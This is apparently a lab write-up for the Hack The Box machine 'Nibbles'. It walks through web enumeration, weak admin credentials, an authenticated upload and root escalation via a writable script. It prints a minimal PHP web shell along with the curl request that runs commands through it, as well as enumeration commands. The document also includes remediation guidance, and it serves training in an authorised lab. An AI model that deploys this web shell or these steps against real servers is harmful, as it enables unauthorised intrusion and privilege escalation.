> [!NOTE]
> **Machine notes.** Credentials and flags are redacted; output is illustrative.
> Complete the machine on Hack The Box for the real values.

## Know — Foundations and terminology

Nibbles is an easy Linux box with a web application, an admin login and a file manager. The path starts with web enumeration, finds a CMS or blog and a hidden admin path, guesses or discovers weak credentials, then abuses an authenticated file upload to get code execution. Local privilege escalation is usually simpler than expected. The box teaches careful web enumeration and checking permissions.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **CMS** | Content management system; Nibbles uses a small blog/CMS with an admin panel. |
| **Directory enumeration** | Trying paths from a wordlist to find unlinked pages such as admin or login. |
| **Authenticated file upload** | An upload feature available after logging in, often allowing PHP or plugin files. |
| **Web shell** | A script placed in a web directory that runs commands when requested. |
| **Sudo misconfiguration** | A user allowed to run a powerful command via sudo without a password. |
| **Enumeration script** | A tool such as linpeas that collects local privilege-escalation clues. |

### Executive summary

Nibbles is a web-led Linux machine. A CMS login, a weak credential and an
authenticated file manager produce code execution. The privilege step is a
permission review that most people overcomplicate.

The machine's teaching point is that authenticated web features are still attack
surface.

### Machine information

| Field | Value |
| --- | --- |
| Platform | Hack The Box |
| Machine | Nibbles |
| Difficulty | Easy |
| Operating system | Linux |
| Category | Web exploitation, Linux privilege escalation |
| Skills | Web enumeration, CMS access, file upload, local enumeration |

### Objectives

- Enumerate a web application and identify its CMS.
- Discover a credential clue that the page itself exposes.
- Use an authenticated feature to gain execution.
- Escalate using a file permission issue rather than a kernel exploit.

### Tools used

| Tool | Purpose |
| --- | --- |
| `nmap` | Service discovery |
| `gobuster` | Directory enumeration |
| Burp Suite | Request manipulation |
| `linpeas` | Local enumeration (optional) |

## Understand — How it works under the hood

A web server hosts a site whose HTML or JavaScript references a hidden admin path. Directory enumeration confirms it. Weak credentials give access to the admin panel, which includes a file upload or editor. If the upload accepts executable server-side files and stores them in the web root, requesting the uploaded file runs code as the web user. For privilege escalation, check sudo -l, SUID files and scripts owned by the user that root runs. Often a simple sudo rule is enough; a long enumeration script is unnecessary.

### How it works, step by step

1. **Enumerate web.** Run Nmap, view source and use gobuster or feroxbuster with a sensible list.
2. **Find admin access.** Locate the login page and test a small set of weak credentials or documented lab hints.
3. **Upload a shell.** Use the admin file manager to upload a minimal web shell in a format the server executes.
4. **Get a foothold.** Request the uploaded file and run basic commands as the web user.
5. **Escalate.** Check sudo -l and permissions, then use the simplest path to root.

## Practice — Step-by-step walkthrough

> Work only in an authorised lab or within a written scope. Use test accounts and test data, keep the request rate low, and stop once you have enough evidence to prove the point.

### Initial reconnaissance

```bash
nmap -Pn -sV -sC -p- <machine-ip> -oN nmap-nibbles.txt
```

Expect SSH and HTTP. Fetch the landing page and read the HTML source, including
comments:

```bash
curl -s http://<machine-ip>/ | sed -n '1,80p'
```

A comment pointing to a directory is the intended hint, not a mistake.

### Enumeration

```bash
gobuster dir -u http://<machine-ip>/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt
```

Then enumerate the discovered path:

```bash
gobuster dir -u http://<machine-ip>/<path>/ -w /usr/share/seclists/Discovery/Web-Content/raft-small-files.txt
```

Look for:

- `README` or configuration files.
- A login panel.
- An admin directory with a file manager.

### Vulnerability identification

Three issues compose the chain:

1. **Credential exposure.** A file or comment reveals a default or weak password.
2. **Weak authentication.** The credential works and is guessable.
3. **Unrestricted upload.** The authenticated file manager allows executable
   content in a served directory.

Individually: information disclosure, weak authentication, unrestricted upload.
Together: remote code execution.

### Exploitation

Authenticate to the admin panel and locate the file manager. Upload a small PHP
webshell:

```php
<?php echo system($_GET['cmd']); ?>
```

Request it and confirm execution:

```bash
curl -s 'http://<machine-ip>/<upload-path>/<file>.php?cmd=id'
```

That output is the finding's evidence. Keep the command read-only.

### Privilege escalation

Enumerate as the web user:

```bash
id
sudo -l
ls -la /home
find / -perm -4000 -type f 2>/dev/null
```

The intended path is a script or file in the user's home that is writable and
executed with higher privilege — a classic permission review rather than a kernel
bug.

Verify before using:

```bash
ls -l <script>
stat <script>
```

If a scheduled job executes it as root, a modification takes effect on the next
run. Do not install a persistent backdoor; demonstrate with a single command and
revert.

> [!TIP]
> When `linpeas` prints a hundred lines, look for the three that mention your user,
> your home directory, or a writable path outside `/tmp`. That is usually the
> intended route.

### Flags and completion evidence

Flags are redacted. Record:

- The exposed clue and where it was.
- The upload path and filename.
- The writable file and its owner/mode.

## Master — Advanced edge cases, chaining and defense

Masters verify how uploads are stored and what user the web server runs as. They prefer a minimal proof over a full interactive shell and clean up uploaded files at the end. For privilege escalation they start with sudo -l, id and file permissions before running automated scripts. They explain the root cause: weak credentials, unrestricted upload of executable files and an over-broad sudo rule. They also test whether the upload path is predictable and whether a web application firewall can be bypassed.

### Defense and remediation

- Enforce strong unique credentials and MFA on admin panels; limit login attempts.
- Allow-list upload types, rename files, store outside the web root and disable execution in upload directories.
- Grant only exact sudo commands and audit file permissions and scheduled jobs.

### Common beginner mistakes

- Using a huge wordlist before checking page source and robots.txt.
- Uploading a full reverse-shell payload when a simple command shell proves access.
- Running a long enumeration script before checking sudo -l.
- Forgetting to remove the uploaded web shell after the lab.

### Lessons learned

- HTML comments are part of the attack surface.
- Authenticated features deserve the same testing as public ones.
- Upload restrictions must be enforced by content and storage location.
- Permission reviews beat kernel exploits for stability.

### Mitigation and remediation

| Issue | Control |
| --- | --- |
| Exposed credentials in files | Remove; rotate; use a secret store |
| Weak authentication | Strong password policy, MFA |
| Unrestricted upload | Content validation, non-executable storage |
| Writable scripts run as root | Correct ownership and permissions |

### References

- Hack The Box — Nibbles.
- OWASP — File Upload Cheat Sheet.
- GTFOBins — local escalation reference.
